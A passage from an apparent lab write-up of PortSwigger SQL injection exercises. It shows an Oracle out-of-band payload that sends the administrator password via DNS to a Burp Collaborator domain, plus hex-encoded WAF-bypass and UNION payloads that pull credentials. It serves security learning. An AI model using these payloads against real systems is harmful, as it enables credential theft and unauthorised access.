This lab requires Burp Collaborator (Burp Suite Professional). Data is exfiltrated via DNS lookups — the injected query causes the database to make a DNS request containing stolen data to an attacker-controlled domain.

**Why it worked:** no visible difference at all; the payload forces a DNS/HTTP lookup to an attacker server (Burp Collaborator) with data embedded in the lookup.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | `TrackingId=...||(SELECT extractvalue(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'||(SELECT password FROM users WHERE username='administrator')||'.BURP_COLLABORATOR_SUBDOMAIN.burpcollaborator.net/"> ]><root>&remote;</root>'),'/l') FROM dual)||'` | DNS exfiltration of password |

**Screenshots:**

None yet — requires Burp Collaborator. Screenshots go in `images/17-blind-out-of-band-data-exfiltration/`.

</details>

---

<details>
<summary>18. SQL injection with filter bypass via XML encoding</summary>

**What I did:**

1. Capture the `POST /product/stock` request and send it to Repeater.
2. Plain SQLi is blocked by the WAF (`1; select pg_sleep(10)--`).
3. Hex-encode the XML entities of the payload (Hackvertor) to bypass the filter.
4. Encoded `ORDER BY 4--` → error; `UNION SELECT NULL--` → `200`.
5. Enumerate tables/columns via `information_schema` (hex-encoded).
6. `UNION SELECT username||'~'||password FROM users--` → extract credentials.
7. Log in as `administrator`.

**Why it worked:** the WAF inspected the encoded form while the back-end decoded the XML entities first — filter and parser disagreed on the payload.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | `1; select pg_sleep(10)--` | Blocked by WAF |
| 2 | Hex-encoded `ORDER BY 4--` | Error |
| 3 | Hex-encoded `UNION SELECT NULL--` | `200 OK` |
| 4 | Hex-encoded `UNION SELECT username||'~'||password FROM users--` | Credentials extracted |
| 5 | Login as `administrator` | Access granted |

**Screenshots:**

![Not solved](images/18-xml-filter-bypass/open.png)

![Capture POST /product/stock](images/18-xml-filter-bypass/capture-xml-request-repeater.png)

![Plain SQLi blocked by WAF](images/18-xml-filter-bypass/sql-injection-waf-blocked.png)

![Hex entity encoding](images/18-xml-filter-bypass/hex-entities-encoding.png)

![Time-based test (encoded)](images/18-xml-filter-bypass/time-based-sqli-test.png)

![ORDER BY 1 (encoded)](images/18-xml-filter-bypass/order-by-1-column-test.png)

![ORDER BY 2 error](images/18-xml-filter-bypass/order-by-2-column-error.png)

![UNION SELECT NULL (encoded)](images/18-xml-filter-bypass/union-select-null-test.png)

![information_schema enumeration](images/18-xml-filter-bypass/information-schema-table-enumeration.png)

![Discover users table](images/18-xml-filter-bypass/users-table-discovery.png)

![Enumerate users columns](images/18-xml-filter-bypass/users-table-column-enumeration.png)

![Extract usernames and passwords](images/18-xml-filter-bypass/extract-usernames-passwords.png)

![Login — administrator](images/18-xml-filter-bypass/administrator-login.png)

![Lab solved](images/18-xml-filter-bypass/solved.png)

</details>